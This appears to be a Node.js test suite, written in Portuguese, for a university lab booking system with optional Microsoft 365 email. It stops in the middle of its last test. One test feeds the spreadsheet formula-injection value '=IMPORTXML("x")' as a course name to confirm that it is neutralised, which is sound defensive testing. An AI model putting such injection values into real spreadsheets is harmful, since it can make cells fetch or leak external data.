// Rode com: node --test testes/*.test.js
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
require('./google-falso.js');
const codigo = fs.readFileSync(path.join(__dirname, '../backend/Code.gs'), 'utf8');

/** Imitação do Microsoft 365: entrada por código, renovação de acesso e envio de e-mail. */
function microsoftFalso(caixa) {
  const ms = {
    conta: 'lab.cde@ime.ufu.br', autorizado: true, renova: true, envio: 202, recusados: new Set(),
    pedidos: [], enviados: [], renovacoes: 0,
    responder(url, opcoes) {
      ms.pedidos.push({ url, opcoes });
      const campos = opcoes.payload;
      if (url.endsWith('/oauth2/v2.0/devicecode')) {
        return { status: 200, corpo: { device_code: 'DISPOSITIVO-' + ms.pedidos.length, user_code: 'ABCD1234', verification_uri: 'https://microsoft.com/devicelogin', expires_in: 900, interval: 5 } };
      }
      if (url.endsWith('/oauth2/v2.0/token') && campos.grant_type === 'refresh_token') {
        if (!ms.renova || campos.refresh_token !== 'renovacao-' + ms.renovacoes) {
          return { status: 400, corpo: { error: 'invalid_grant', error_description: 'AADSTS700082: The refresh token has expired due to inactivity. Trace ID: abc Correlation ID: def' } };
        }
        ms.renovacoes++;
        return { status: 200, corpo: { access_token: 'acesso-' + ms.renovacoes, refresh_token: 'renovacao-' + ms.renovacoes, expires_in: 3600 } };
      }
      if (url.endsWith('/oauth2/v2.0/token')) {
        if (!ms.autorizado) return { status: 400, corpo: { error: 'authorization_pending', error_description: 'AADSTS70016: pending' } };
        const identidade = 'cabecalho.' + Buffer.from(JSON.stringify({ preferred_username: ms.conta })).toString('base64url') + '.assinatura';
        return { status: 200, corpo: { access_token: 'acesso-0', refresh_token: 'renovacao-0', id_token: identidade, expires_in: 3600 } };
      }
      if (url === 'https://graph.microsoft.com/v1.0/me/sendMail') {
        const acesso = opcoes.headers.Authorization;
        if (ms.recusados.has(acesso)) return { status: 401, corpo: { error: { code: 'InvalidAuthenticationToken', message: 'Token vencido.' } } };
        if (ms.envio !== 202) return { status: ms.envio, corpo: { error: { code: 'Erro', message: 'Motivo da Microsoft.' } } };
        const pedido = JSON.parse(campos);
        ms.enviados.push({ acesso, ...pedido });
        caixa.push({ para: pedido.message.toRecipients[0].emailAddress.address, assunto: pedido.message.subject });
        return { status: 202, corpo: '' };
      }
      return { status: 404, corpo: '' };
    },
  };
  return ms;
}
const ID_APP = '11111111-2222-3333-4444-555555555555';
const destinos = (lista) => lista.map((d) => d.emailAddress.address);

function montar(fonte = codigo) {
  let relogio = new Date('2027-03-01T10:00:00-03:00');
  let semEmail = false;
  let cota = 100;
  let janela = () => undefined;
  let semAcesso = false;
  const caixa = []; // tudo o que saiu, na ordem, pelo Google ou pelo Microsoft 365
  const ms = microsoftFalso(caixa);
  const falso = criarGoogleFalso({
    agora: () => relogio, falharEmail: () => semEmail, cota: () => cota, console: { error() {} },
    buscar: (url, o) => ms.responder(url, o), responder: (tipo, texto) => janela(tipo, texto),
    semAcesso: () => semAcesso,
  });
  const pelosCorreios = falso.emails.push.bind(falso.emails);
  falso.emails.push = (m) => { caixa.push({ para: m.to, assunto: m.subject }); return pelosCorreios(m); };
  const api = carregarBackend(fonte, falso);
  const aba = (n) => falso.planilha.getSheetByName(n);
  const inserir = (n, l) => aba(n).getRange(aba(n).getLastRow() + 1, 1, 1, l.length).setValues([l]);
  inserir('Professores', ['Ana@ufu.br', 'Ana', 'professor', 'sim']);
  inserir('Professores', ['bia@ufu.br', 'Bia', 'professor', 'sim']);
  inserir('Professores', ['ex@ufu.br', 'Ex', 'professor', 'não']);
  const codigoDe = (e) => caixa.filter((m) => m.para === e && /Código/.test(m.assunto)).at(-1).assunto.slice(-6);
  const entrar = (email) => {
    assert.equal(api({ acao: 'pedirCodigo', email }).ok, true);
    const r = api({ acao: 'entrar', email, codigo: codigoDe(email.toLowerCase()) });
    assert.equal(r.ok, true);
    return r.token;
  };
  const reservar = (token, itens, mais) => api({ acao: 'reservar', token, itens, disciplina: 'Amostragem', usuarios: 20, ...mais });
  // A coordenação conecta a conta do laboratório pelo menu, aceitando cada janela.
  const conectar = () => {
    janela = (tipo, texto) => (tipo === 'pergunta' ? ID_APP : /mesmo assim/.test(texto) ? 'yes' : undefined);
    api.menu.conectarEmail();
    janela = () => undefined;
    ms.enviados.length = 0;
  };
  return {
    api, falso, aba, inserir, entrar, reservar, codigoDe, ms, conectar, menu: api.menu, props: falso.propriedades,
    janelas: falso.dialogos, naJanela: (f) => { janela = f; },
    em: (s) => { relogio = new Date(s); }, cortarEmail: (v) => { semEmail = v; }, definirCota: (v) => { cota = v; },
    perderPlanilhas: (v) => { semAcesso = v; },
  };
}
const dia = (r, data) => r.dias.find((d) => d.data === data);

test('a grade fixa de 2027/1 aparece e nenhum e-mail vaza', () => {
  const s = montar();
  s.reservar(s.entrar('ana@ufu.br'), [{ data: '2027-03-02', periodos: ['M1'] }]);
  const r = s.api({ acao: 'agenda', inicio: '2027-03-01' });
  assert.deepEqual(dia(r, '2027-03-01').ocupacoes[0].periodos, ['N1', 'N2']);
  assert.equal(dia(r, '2027-03-02').ocupacoes.length, 2);
  assert.ok(!JSON.stringify(r).includes('@'));
});

test('dupla reserva é recusada, inclusive T6 contra N1, que se sobrepõem', () => {
  const s = montar();
  const ana = s.entrar('ana@ufu.br');
  const bia = s.entrar('bia@ufu.br');
  assert.equal(s.reservar(ana, [{ data: '2027-03-03', periodos: ['T6'] }]).ok, true);
  for (const p of ['T6', 'N1']) {
    const r = s.reservar(bia, [{ data: '2027-03-03', periodos: [p] }]);
    assert.equal(r.ok, false);
    assert.equal(r.conflitos.length, 1);
  }
  assert.equal(s.reservar(bia, [{ data: '2027-03-03', periodos: ['T5', 'N2'] }]).ok, true);
  assert.equal(s.reservar(bia, [{ data: '2027-03-01', periodos: ['T6'] }]).ok, false, 'choca com a grade fixa');
});

test('repetição semanal pula feriado e segue as reposições', () => {
  const s = montar();
  const r = s.reservar(s.entrar('ana@ufu.br'), [{ data: '2027-03-05', periodos: ['M4', 'M5'] }], { repetirAte: '2027-04-09' });
  assert.deepEqual(r.criadas.map((c) => c.data),
    ['2027-03-05', '2027-03-12', '2027-03-19', '2027-03-23', '2027-04-02', '2027-04-09']);
  assert.deepEqual(r.pulados, [{ data: '2027-03-26', motivo: 'Sexta-feira Santa' }]);
  const a = s.api({ acao: 'agenda', inicio: '2027-03-22' });
  assert.equal(dia(a, '2027-03-23').reposicao, 'sexta');
  assert.ok(dia(a, '2027-03-23').ocupacoes.some((o) => o.titulo === 'Estatística Computacional'));
  assert.ok(!dia(a, '2027-03-23').ocupacoes.some((o) => o.titulo === 'Análise de Regressão'));
});

test('conflito na série não grava nada até a pessoa aceitar pular', () => {
  const s = montar();
  const ana = s.entrar('ana@ufu.br');
  const bia = s.entrar('bia@ufu.br');
  s.reservar(ana, [{ data: '2027-03-10', periodos: ['M1'] }]);
  const itens = [{ data: '2027-03-03', periodos: ['M1'] }];
  const antes = s.aba('Reservas').getLastRow();
  const r = s.reservar(bia, itens, { repetirAte: '2027-03-17' });
  assert.deepEqual([r.ok, r.livres, s.aba('Reservas').getLastRow()], [false, 2, antes]);
  assert.equal(s.reservar(bia, itens, { repetirAte: '2027-03-17', pularConflitos: true }).criadas.length, 2);
});

test('recusa passado, domingo, feriado, fora do semestre e dados inválidos', () => {
  const s = montar();
  const t = s.entrar('ana@ufu.br');
  const nao = (data, periodos, mais) => assert.equal(s.reservar(t, [{ data, periodos }], mais).ok, false, data);
  nao('2027-03-01', ['M1']);
  nao('2027-03-07', ['M1']);
  nao('2027-04-21', ['M1']);
  nao('2027-07-20', ['M1']);
  nao('2027-02-30', ['M1']);
  nao('2027-03-03', ['X9']);
  nao('2027-03-03', []);
  nao('2027-03-03', ['M1'], { disciplina: ' ' });
  nao('2027-03-03', ['M1'], { usuarios: 0 });
  nao('2027-03-03', ['M1'], { repetirAte: '2027-08-10' });
  assert.equal(s.aba('Reservas').getLastRow(), 1);
});

test('acesso: cadastro, inativo, tentativas, espera e validade', () => {
  const s = montar();
  assert.equal(s.api({ acao: 'pedirCodigo', email: 'aluno@ufu.br' }).ok, false);
  assert.equal(s.api({ acao: 'pedirCodigo', email: 'ex@ufu.br' }).ok, false);
  assert.equal(s.api({ acao: 'pedirCodigo', email: 'ANA@ufu.br ' }).ok, true);
  assert.equal(s.api({ acao: 'pedirCodigo', email: 'ana@ufu.br' }).ok, false, 'um por minuto');
  const certo = s.codigoDe('ana@ufu.br');
  const errado = certo === '000000' ? '111111' : '000000';
  for (let i = 0; i < 5; i++) assert.equal(s.api({ acao: 'entrar', email: 'ana@ufu.br', codigo: errado }).ok, false);
  assert.equal(s.api({ acao: 'entrar', email: 'ana@ufu.br', codigo: certo }).ok, false, 'código queimado');
  const t = s.entrar('bia@ufu.br');
  assert.equal(s.api({ acao: 'entrar', email: 'bia@ufu.br', codigo: s.codigoDe('bia@ufu.br') }).ok, false, 'uso único');
  s.em('2027-03-01T17:00:00-03:00');
  assert.equal(s.api({ acao: 'minhas', token: t }).entrar, true);
  assert.equal(s.reservar('x', [{ data: '2027-03-03', periodos: ['M1'] }]).entrar, true);
});

test('manter conectado dura 120 dias, e sair ou desativar o cadastro encerra', () => {
  const s = montar();
  s.api({ acao: 'pedirCodigo', email: 'ana@ufu.br' });
  const { token } = s.api({ acao: 'entrar', email: 'ana@ufu.br', codigo: s.codigoDe('ana@ufu.br'), lembrar: true });
  s.em('2027-06-20T10:00:00-03:00');
  assert.equal(s.api({ acao: 'minhas', token }).ok, true);
  s.aba('Professores').getRange(3, 4).setValue('não');
  assert.equal(s.api({ acao: 'minhas', token }).entrar, true);
  s.aba('Professores').getRange(3, 4).setValue('sim');
  assert.equal(s.api({ acao: 'minhas', token }).ok, true);
  s.em('2027-07-01T10:00:00-03:00');
  assert.equal(s.api({ acao: 'minhas', token }).entrar, true, 'venceu');
  s.em('2027-06-20T10:00:00-03:00');
  s.api({ acao: 'sair', token });
  assert.equal(s.api({ acao: 'minhas', token }).entrar, true);
});

test('cancelar: só quem reservou ou a coordenação, e o horário volta a ficar livre', () => {
  const s = montar();
  const ana = s.entrar('ana@ufu.br');
  const bia = s.entrar('bia@ufu.br');
  const coord = s.entrar('lab.cde@ime.ufu.br');
  s.reservar(ana, [{ data: '2027-03-03', periodos: ['M1'] }], { repetirAte: '2027-03-31' });
  const lista = s.api({ acao: 'minhas', token: ana }).reservas;
  assert.equal(lista.length, 5);
  assert.equal(s.api({ acao: 'cancelar', token: bia, id: lista[0].id }).ok, false);
  assert.equal(s.api({ acao: 'cancelar', token: ana, id: lista[0].id }).canceladas, 1);
  assert.equal(s.reservar(bia, [{ data: '2027-03-03', periodos: ['M1'] }]).ok, true);
  assert.equal(s.api({ acao: 'cancelar', token: coord, id: lista[2].id, serie: true }).canceladas, 3);
  assert.deepEqual(s.api({ acao: 'minhas', token: ana }).reservas.map((r) => r.data), ['2027-03-10']);
  assert.match(s.falso.emails.at(-1).body, /A coordenação cancelou/);
});

test('fórmula no nome da disciplina é neutralizada e e-mail fora do ar não perde a reserva', () => {
  const s = montar();
  const t = s.entrar('ana@ufu.br');
  s.cortarEmail(true);
  assert.equal(s.reservar(t, [{ data: '2027-03-03', periodos: ['M1'] }], { disciplina: '=IMPORTXML("x")' }).ok, true);
  assert.equal(s.aba('Reservas').getDataRange().getValues()[1][4], 'IMPORTXML("x")');
});

test('datas digitadas na planilha como DD/MM/AAAA funcionam', () => {
  const s = montar();
  s.inserir('Bloqueios', ['03/03/2027', '', 'M1,M2', 'Manutenção']);
  const t = s.entrar('ana@ufu.br');
  assert.equal(s.reservar(t, [{ data: '2027-03-03', periodos: ['M2'] }]).ok, false);
  assert.equal(s.reservar(t, [{ data: '2027-03-03', periodos: ['M3'] }]).ok, true);
});

test('antecedência mínima, quando exigida', () => {
  const s = montar(codigo.replace('EXIGIR_ANTECEDENCIA = false', 'EXIGIR_ANTECEDENCIA = true'));
  const t = s.entrar('ana@ufu.br');
  assert.equal(s.reservar(t, [{ data: '2027-03-03', periodos: ['M1'] }]).ok, false);
  assert.equal(s.reservar(t, [{ data: '2027-03-04', periodos: ['M1'] }]).ok, true);
});

test('docente não cancela reserva de colega, e tirar o papel de coordenador na planilha vale na hora', () => {
  const s = montar();
  s.inserir('Professores', ['carla@exemplo.br', 'Carla', 'coordenador', 'sim']);
  const ana = s.entrar('ana@ufu.br');
  const bia = s.entrar('bia@ufu.br');
  const carla = s.entrar('carla@exemplo.br');
  s.reservar(ana, [{ data: '2027-03-03', periodos: ['M1'] }], { repetirAte: '2027-03-17' });
  const daAna = () => s.api({ acao: 'minhas', token: ana }).reservas;
  const id = daAna()[0].id;

  // Colega sem o papel: nem um dia, nem a série, nem com um id inventado.
  for (const pedido of [{ id }, { id, serie: true }, { id: id + 'x' }]) {
    const r = s.api({ acao: 'cancelar', token: bia, ...pedido });
    assert.equal(r.ok, false);
  }
  assert.match(s.api({ acao: 'cancelar', token: bia, id }).erro, /Só quem reservou ou a coordenação/);
  assert.equal(s.api({ acao: 'minhas', token: bia }).pessoa.coordenador, false);

  // A planilha deixa de dizer "coordenador": a sessão que já estava aberta perde o poder na hora.
  assert.equal(s.api({ acao: 'minhas', token: carla }).pessoa.coordenador, true);
  const professores = s.aba('Professores');
  professores.getRange(professores.getLastRow(), 3).setValue('professor');
  assert.equal(s.api({ acao: 'cancelar', token: carla, id, serie: true }).ok, false);
  assert.equal(s.api({ acao: 'minhas', token: carla }).pessoa.coordenador, false);

  assert.equal(daAna().length, 3); // nada foi cancelado
  assert.equal(s.api({ acao: 'cancelar', token: ana, id }).canceladas, 1); // quem reservou continua podendo
});

test('instalar cadastra o e-mail do laboratório como coordenação, nunca a conta Google de quem instala', () => {
  const s = montar();
  const linhas = s.aba('Professores').getDataRange().getValues();
  assert.deepEqual(linhas[1], ['lab.cde@ime.ufu.br', 'Coordenação do laboratório', 'coordenador', 'sim']);
  assert.ok(!JSON.stringify(linhas).includes('coordenacao@exemplo.br')); // a conta de quem instala, no Google simulado
  assert.equal(s.api({ acao: 'pedirCodigo', email: 'coordenacao@exemplo.br' }).ok, false);
});

test('a cópia dos avisos vai só para o e-mail do laboratório, seja quem for a coordenação', () => {
  const s = montar();
  s.inserir('Professores', ['carla@exemplo.br', 'Carla', 'coordenador', 'sim']);
  s.inserir('Professores', ['carla.pessoal@exemplo.com', 'Carla', 'coordenador', 'sim']);
  const ana = s.entrar('ana@ufu.br');
  const carla = s.entrar('carla@exemplo.br');
  const lab = s.entrar('lab.cde@ime.ufu.br');
  s.falso.emails.length = 0;

  const r = s.reservar(ana, [{ data: '2027-03-03', periodos: ['M1'] }]);
  s.reservar(carla, [{ data: '2027-03-03', periodos: ['M2'] }]); // a própria coordenação reserva
  s.api({ acao: 'cancelar', token: carla, id: s.api({ acao: 'minhas', token: ana }).reservas[0].id }); // e cancela a de outra pessoa
  s.reservar(lab, [{ data: '2027-03-03', periodos: ['M3'] }]); // a caixa do laboratório não recebe cópia de si mesma
  assert.equal(r.ok, true);
  assert.deepEqual(s.falso.emails.map((m) => [m.subject.split(':')[0], m.to, m.bcc]), [
    ['Reserva confirmada', 'ana@ufu.br', 'lab.cde@ime.ufu.br'],
    ['Reserva confirmada', 'carla@exemplo.br', 'lab.cde@ime.ufu.br'],
    ['Reserva cancelada', 'ana@ufu.br', 'lab.cde@ime.ufu.br'],
    ['Reserva confirmada', 'lab.cde@ime.ufu.br', undefined],
  ]);
  assert.ok(!JSON.stringify(s.falso.emails.map((m) => [m.to, m.bcc])).includes('carla.pessoal'));
});

test('cota baixa do Google fica para os códigos', () => {
  const s = montar();
  const t = s.entrar('ana@ufu.br');
  s.falso.emails.length = 0;
  s.reservar(t, [{ data: '2027-03-03', periodos: ['M1'] }]);
  assert.deepEqual(s.falso.emails.map((m) => [m.to, m.bcc]), [['ana@ufu.br', 'lab.cde@ime.ufu.br']]);
  assert.equal(s.falso.emails[0].replyTo, 'lab.cde@ime.ufu.br');
  s.definirCota(40);
  assert.equal(s.reservar(t, [{ data: '2027-03-03', periodos: ['M2'] }]).ok, true);
  assert.equal(s.falso.emails.length, 1);
  assert.equal(s.api({ acao: 'pedirCodigo', email: 'bia@ufu.br' }).ok, true);
});

test('a agenda guardada nunca fica atrás de uma reserva, cancelamento ou edição', () => {
  const s = montar();
  const t = s.entrar('ana@ufu.br');
  const ver = () => dia(s.api({ acao: 'agenda' }), '2027-03-03').ocupacoes.length;
  assert.equal(ver(), 0);
  const r = s.reservar(t, [{ data: '2027-03-03', periodos: ['M1'] }]);
  assert.equal(dia(r.agenda, '2027-03-03').ocupacoes.length, 1);
  assert.equal(r.minhas.reservas.length, 1);
  assert.equal(ver(), 1);
  const c = s.api({ acao: 'cancelar', token: t, id: r.minhas.reservas[0].id });
  assert.deepEqual([c.minhas.reservas.length, ver()], [0, 0]);
  s.inserir('Bloqueios', ['2027-03-03', '', '', 'Manutenção']);
  assert.equal(ver(), 0, 'ainda guardada');
  simularEdicao();
  assert.equal(ver(), 1);
});

test('exige o nome da disciplina ou da atividade e guarda o tipo', () => {
  const s = montar();
  const t = s.entrar('ana@ufu.br');
  const itens = [{ data: '2027-03-03', periodos: ['M1'] }];
  assert.match(s.reservar(t, itens, { tipo: 'atividade', disciplina: ' 12 ' }).erro, /nome da atividade/);
  assert.equal(s.reservar(t, itens, { tipo: 'atividade', disciplina: 'Minicurso de R' }).ok, true);
  assert.equal(s.aba('Reservas').getDataRange().getValues()[1][13], 'atividade');
});

/* ---------- E-mail do laboratório pelo Microsoft 365 ---------- */

test('sem conexão, tudo sai pelo Google e nada é pedido à Microsoft', () => {
  const s = montar();
  s.reservar(s.entrar('ana@ufu.br'), [{ data: '2027-03-02', periodos: ['M1'] }]);
  assert.equal(s.falso.emails.length, 2);
  assert.equal(s.falso.pedidos.length, 0);
  s.menu.testarEmail();
  assert.match(s.janelas.at(-1), /não está conectado/);
});

test('pelo Google, cada e-mail termina dizendo que é automático e para onde escrever', () => {
  const s = montar();
  s.reservar(s.entrar('ana@ufu.br'), [{ data: '2027-03-02', periodos: ['M1'] }]);
  const [codigo, aviso] = s.falso.emails;
  assert.match(codigo.body, /^Olá, Ana\.\n\nSeu código/);
  assert.match(aviso.body, /^O laboratório está reservado\./);
  for (const m of [codigo, aviso]) {
    assert.equal(m.replyTo, 'lab.cde@ime.ufu.br');
    assert.match(m.body, /\n\n--\nEsta é uma mensagem automática[^\n]*\nO endereço que a enviou não é lido\. Para falar com o laboratório, escreva para lab\.cde@ime\.ufu\.br\.$/);
  }
});

test('pelo e-mail do laboratório, o aviso de mensagem automática não aparece', () => {
  const s = montar();
  s.conectar();
  s.reservar(s.entrar('ana@ufu.br'), [{ data: '2027-03-02', periodos: ['M1'] }]);
  assert.equal(s.ms.enviados.length, 2);
  for (const m of s.ms.enviados) assert.doesNotMatch(m.message.body.content, /mensagem automática|não é lido/);
});

test('pelo menu da planilha, a coordenação conecta a conta do laboratório', () => {
  const s = montar();
  s.menu.onOpen();
  assert.deepEqual(s.falso.menus[0].itens.map((i) => i[1]), ['conectarEmail', 'testarEmail', 'desconectarEmail', 'planilhaDeMensagens']);
  s.naJanela((tipo) => (tipo === 'pergunta' ? ' ' + ID_APP + ' ' : undefined));
  s.menu.conectarEmail();

  const [inicio, troca] = s.ms.pedidos;
  assert.equal(inicio.url, 'https://login.microsoftonline.com/ime.ufu.br/oauth2/v2.0/devicecode');
  assert.equal(inicio.opcoes.payload.client_id, ID_APP);
  assert.match(inicio.opcoes.payload.scope, /offline_access .*Mail\.Send$/);
  assert.equal(troca.opcoes.payload.grant_type, 'urn:ietf:params:oauth:grant-type:device_code');
  assert.equal(troca.opcoes.payload.device_code, 'DISPOSITIVO-1');
  assert.match(s.janelas[1], /microsoft\.com\/devicelogin[\s\S]*ABCD1234[\s\S]*lab\.cde@ime\.ufu\.br[\s\S]*até 10:15/);
  assert.match(s.janelas.at(-1), /agora saem de lab\.cde@ime\.ufu\.br/);

  // O teste vai para a própria caixa do laboratório, e nada passa pelo Google.
  assert.deepEqual(s.ms.enviados.map((e) => [destinos(e.message.toRecipients), e.acesso]), [[['lab.cde@ime.ufu.br'], 'Bearer acesso-0']]);
  assert.equal(s.falso.emails.length, 0);
  assert.equal(s.props.get('ms:renovacao'), 'renovacao-0');
  assert.equal(s.props.get('ms:conta'), 'lab.cde@ime.ufu.br');
  assert.equal(s.props.has('ms:pendente'), false);

  s.menu.testarEmail();
  assert.match(s.janelas.at(-1), /Teste enviado de lab\.cde@ime\.ufu\.br/);
  assert.equal(s.ms.enviados.length, 2);
});

test('conectado, códigos e avisos saem do e-mail do laboratório, mesmo com a cota do Google no fim', () => {
  const s = montar();
  s.conectar();
  s.definirCota(0);
  const token = s.entrar('ana@ufu.br');
  const r = s.reservar(token, [{ data: '2027-03-02', periodos: ['M1'] }]);
  assert.equal(r.ok, true);
  const [codigo, aviso] = s.ms.enviados;
  assert.match(codigo.message.subject, /^Código de acesso: \d{6}$/);
  assert.deepEqual(destinos(codigo.message.toRecipients), ['ana@ufu.br']);
  assert.deepEqual(codigo.message.bccRecipients, []);
  assert.equal(codigo.message.body.contentType, 'Text');
  assert.match(codigo.message.body.content, /Olá, Ana\.\n\nSeu código/);
  assert.equal(codigo.saveToSentItems, false); // o código não fica na pasta de enviados do laboratório
  assert.match(aviso.message.subject, /^Reserva confirmada/);
  assert.deepEqual(destinos(aviso.message.bccRecipients), ['lab.cde@ime.ufu.br']);
  assert.equal(aviso.saveToSentItems, true);
  assert.equal(s.ms.enviados.length, 2);
  assert.equal(s.falso.emails.length, 0);
});

test('quem entra com outra conta é avisado e só conecta se confirmar', () => {
  const s = montar();
  s.ms.conta = 'Fulano@ufu.br';
  s.naJanela((tipo) => (tipo === 'pergunta' ? ID_APP : undefined));
  s.menu.conectarEmail();
  assert.match(s.janelas.at(-1), /Você entrou como fulano@ufu\.br, e não como lab\.cde@ime\.ufu\.br/);
  assert.equal(s.props.has('ms:renovacao'), false);
  assert.equal(s.ms.enviados.length, 0);

  s.naJanela((tipo, texto) => (tipo === 'pergunta' ? ID_APP : /mesmo assim/.test(texto) ? 'yes' : undefined));
  s.menu.conectarEmail();
  assert.equal(s.props.get('ms:conta'), 'fulano@ufu.br');
  assert.match(s.janelas.at(-1), /agora saem de fulano@ufu\.br/);
});

test('se a autorização ainda não chegou, o mesmo código serve na tentativa seguinte', () => {
  const s = montar();
  let perguntas = 0;
  s.naJanela((tipo) => { if (tipo === 'pergunta') { perguntas++; return ID_APP; } return undefined; });
  s.ms.autorizado = false;
  s.menu.conectarEmail();
  assert.match(s.janelas.at(-1), /ainda não recebeu a sua autorização[\s\S]*ABCD1234/);
  assert.equal(s.props.has('ms:renovacao'), false);

  s.ms.autorizado = true;
  s.menu.conectarEmail();
  assert.equal(perguntas, 1);
  assert.equal(s.ms.pedidos.filter((p) => p.url.endsWith('/devicecode')).length, 1);
  assert.equal(s.props.get('ms:conta'), 'lab.cde@ime.ufu.br');
});

test('código vencido, ID malformado e janela cancelada não deixam nada pela metade', () => {
  const s = montar();
  s.naJanela((tipo) => (tipo === 'pergunta' ? 'não sei' : undefined));
  s.menu.conectarEmail();
  assert.match(s.janelas.at(-1), /não parece um ID de aplicativo/);
  assert.equal(s.ms.pedidos.length, 0);

  s.naJanela(() => undefined); // fecha a pergunta sem responder
  s.menu.conectarEmail();
  assert.equal(s.ms.pedidos.length, 0);

  s.naJanela((tipo) => (tipo === 'pergunta' ? ID_APP : 'cancel')); // recebe o código e desiste
  s.menu.conectarEmail();
  assert.equal(s.ms.pedidos.length, 1);
  s.em('2027-03-01T10:20:00-03:00'); // o código valia 15 minutos
  s.naJanela((tipo) => (tipo === 'pergunta' ? ID_APP : undefined));
  s.menu.conectarEmail();
  assert.equal(s.ms.pedidos.filter((p) => p.url.endsWith('/devicecode')).length, 2);
  assert.equal(s.props.get('ms:renovacao'), 'renovacao-0');
});

test('se o envio de teste falhar, a conexão não fica ativa', () => {
  const s = montar();
  s.ms.envio = 403;
  s.naJanela((tipo) => (tipo === 'pergunta' ? ID_APP : undefined));
  s.menu.conectarEmail();
  assert.match(s.janelas.at(-1), /envio de teste falhou[\s\S]*HTTP 403[\s\S]*Motivo da Microsoft/);
  assert.equal(s.props.has('ms:renovacao'), false);
  s.ms.envio = 202;
  s.entrar('ana@ufu.br');
  assert.equal(s.falso.emails.length, 1); // o código saiu pelo Google
});

test('o acesso vencido é renovado e o novo token de renovação fica guardado', () => {
  const s = montar();
  s.conectar();
  s.em('2027-03-01T11:30:00-03:00'); // o token de acesso valia uma hora
  s.entrar('ana@ufu.br');
  assert.equal(s.ms.enviados[0].acesso, 'Bearer acesso-1');
  assert.equal(s.props.get('ms:renovacao'), 'renovacao-1');
  assert.equal(s.falso.emails.length, 0);
});

test('acesso recusado antes da hora é trocado e o envio é repetido', () => {
  const s = montar();
  s.conectar();
  s.ms.recusados.add('Bearer acesso-0');
  s.entrar('ana@ufu.br');
  assert.equal(s.ms.enviados[0].acesso, 'Bearer acesso-1');
  assert.equal(s.falso.emails.length, 0);
});

test('se a conexão cair, o código sai pelo Google e o laboratório é avisado uma vez por dia', () => {
  const s = montar();
  s.conectar();
  s.em('2027-03-01T12:00:00-03:00');
  s.ms.renova = false; // a Microsoft cancelou a autorização
  s.entrar('ana@ufu.br'); // entrar continua funcionando
  assert.deepEqual(s.falso.emails.map((m) => m.to), ['lab.cde@ime.ufu.br', 'ana@ufu.br']);
  assert.match(s.falso.emails[0].body, /Conectar o e-mail do laboratório[\s\S]*Refaça a conexão[\s\S]*AADSTS700082/);
  assert.ok(!/Trace ID/.test(s.falso.emails[0].body));
  assert.equal(s.falso.emails[1].replyTo, 'lab.cde@ime.ufu.br');

  s.entrar('bia@ufu.br');
  assert.equal(s.falso.emails.length, 3); // sem segundo aviso no mesmo dia
  s.em('2027-03-02T09:00:00-03:00');
  s.entrar('ana@ufu.br');
  assert.equal(s.falso.emails.length, 5); // no dia seguinte, avisa de novo

  s.menu.testarEmail();
  assert.match(s.janelas.at(-1), /O envio falhou[\s\S]*AADSTS700082/);
});

test('falha passageira da Microsoft usa o Google sem alarmar ninguém', () => {
  const s = montar();
  s.conectar();
  s.ms.envio = 503;
  s.entrar('ana@ufu.br');
  assert.deepEqual(s.falso.emails.map((m) => m.to), ['ana@ufu.br']);
  s.ms.envio = 202;
  s.em('2027-03-01T10:05:00-03:00');
  s.entrar('bia@ufu.br');
  assert.equal(s.falso.emails.length, 1); // a conexão continua de pé
});

test('desconectar devolve o envio ao Google e guarda o ID para a próxima conexão', () => {
  const s = montar();
  s.conectar();
  s.naJanela(() => undefined); // não confirma
  s.menu.desconectarEmail();
  assert.equal(s.props.get('ms:renovacao'), 'renovacao-0');
  s.naJanela(() => 'yes');
  s.menu.desconectarEmail();
  assert.equal(s.props.has('ms:renovacao'), false);
  assert.equal(s.props.has('ms:conta'), false);
  s.entrar('ana@ufu.br');
  assert.equal(s.falso.emails.length, 1);

  s.naJanela((tipo) => (tipo === 'pergunta' ? '' : undefined)); // em branco: o mesmo ID de antes
  s.menu.conectarEmail();
  assert.equal(s.ms.pedidos.at(-3).opcoes.payload.client_id, ID_APP);
  assert.equal(s.props.get('ms:conta'), 'lab.cde@ime.ufu.br');
});

/* ---------- Mensagens ao laboratório ---------- */

const mensagem = (s, mais) => s.api({
  acao: 'mensagem', tipo: 'problema', vinculo: 'estudante', texto: 'O computador 12 não liga desde ontem.', ...mais,
});
/** As planilhas que o sistema criou fora da de reservas. A de mensagens é a única. */
const arquivos = (s) => [...s.falso.arquivos.values()];
const guardadas = (s, n = 0) => (arquivos(s)[n] ? arquivos(s)[n].getSheetByName('Mensagens').getDataRange().getValues().slice(1) : []);

test('mensagem ao laboratório: qualquer pessoa envia sem entrar, fica em uma planilha separada e o laboratório é avisado', () => {
  const s = montar();
  assert.equal(arquivos(s).length, 0); // a planilha de mensagens nasce com a primeira mensagem
  assert.deepEqual(s.api({ acao: 'agenda' }).mensagens, { minimo: 10, maximo: 2000 });

  const r = mensagem(s, {
    tipo: 'reclamacao', texto: 'O ar-condicionado não funciona.\r\nA sala fica muito quente à tarde.',
    nome: ' Carla  Souza ', email: 'Carla@Exemplo.br',
  });
  assert.deepEqual(r, { ok: true });
  assert.deepEqual(arquivos(s).map((a) => [a.getName(), a.getSheets().map((aba) => aba.getName())]), [['Mensagens do LabCD&E', ['Mensagens']]]);
  assert.equal(s.props.get('mensagens:planilha'), arquivos(s)[0].getId());
  const linhas = arquivos(s)[0].getSheetByName('Mensagens').getDataRange().getValues();
  assert.deepEqual(linhas[0], ['recebida_em', 'assunto', 'de', 'mensagem', 'nome', 'email', 'situacao']);
  assert.deepEqual(linhas[1], ['2027-03-01 10:00', 'Reclamação', 'Estudante',
    'O ar-condicionado não funciona.\nA sala fica muito quente à tarde.', 'Carla Souza', 'carla@exemplo.br', 'nova']);

  assert.equal(s.falso.emails.length, 1);
  const [aviso] = s.falso.emails;
  assert.equal(aviso.to, 'lab.cde@ime.ufu.br');
  assert.equal(aviso.bcc, undefined);
  assert.equal(aviso.subject, 'Mensagem pelo site: Reclamação (Estudante)');
  assert.match(aviso.body, /Nome: Carla Souza\nE-mail: carla@exemplo\.br\nRecebida em: 01\/03\/2027, 10:00\n\nO ar-condicionado não funciona\.\nA sala fica muito quente à tarde\./);
  assert.ok(aviso.body.includes('planilha de mensagens:\n' + arquivos(s)[0].getUrl() + '\nNome e e-mail foram digitados'));

  // Nada disso encosta na planilha de reservas.
  assert.equal(s.aba('Mensagens'), null);
  for (const nome of ['Professores', 'Reservas', 'Grade', 'Semestres', 'Bloqueios', 'Reposicoes']) {
    assert.ok(!JSON.stringify(s.aba(nome).getDataRange().getValues()).includes('ar-condicionado'), nome);
  }

